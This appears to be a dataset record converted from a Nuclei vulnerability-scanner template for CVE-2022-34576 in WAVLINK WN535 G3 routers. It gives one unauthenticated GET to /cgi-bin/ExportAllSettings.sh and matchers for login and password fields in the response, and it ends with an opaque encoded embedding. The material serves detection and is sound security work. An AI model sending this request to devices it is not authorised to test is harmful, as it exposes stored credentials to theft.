# Slot: 2f3cebf0e04bf69c
## Domain
security/nuclei/high

## Invariant
WAVLINK WN535 G3 - Improper Access Control

## Context
tags: cve, cve2022, wavlink, exposure, vuln
cwe: 
provenance: nuclei-templates/http/cves/2022/CVE-2022-34576.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/cgi-bin/ExportAllSettings.sh']

## Gate
- word part=body values=['Login=', 'Password=', 'Model=', 'AuthMode='] cond=and
- status part=body values=[200] cond=or

## Embedding
6doCAiDyEA/oAwH0DxP6BwH1CRUQChzy9A8G8fG77PP79/T55gUEBxQU9OD5A/4DH/v0CvwG/vssBvITEBLBGhYTCe79DeYD6BshC+/w//H4/v3pBfr9GQMP6uASCvPqMP/hfeEB/fwnCej2Ef4j+BHe/QsH9/4A/+keAwIM+CD6B/T2AwD8/AX3HPcH+/X7ABraEwzy/ynzCu8LEwgFBgf04jwM4QEQ8vHzBQP7/f34Ef0O5wH+DQ8F8gwKDufu5vgB/O7xDd0s/wME3Qn06wD39QXvA+b38BMPEv8Y74EJ8wTo+fr1/e4SIPLd9RQKDwMV/Pv/AQcWN/sJ7RAF+ff8FPEi9fsB/vrbHvP0Awb9BgX1HBgG7gPxGRj8/+P5/w/6HgH1KQ8O+wLh6vL5+AMCA/UICxIjBvbq7eEj74/3CAvq/Rjs1fvzEvYGEBX99gUD9f5CDvf29xwFBPL0HwcaAxYEEf/zFv33EPMMCCUCAu/+AgoKCOn5BgXx+Qv8

## Metadata
- source: marked
- severity: high
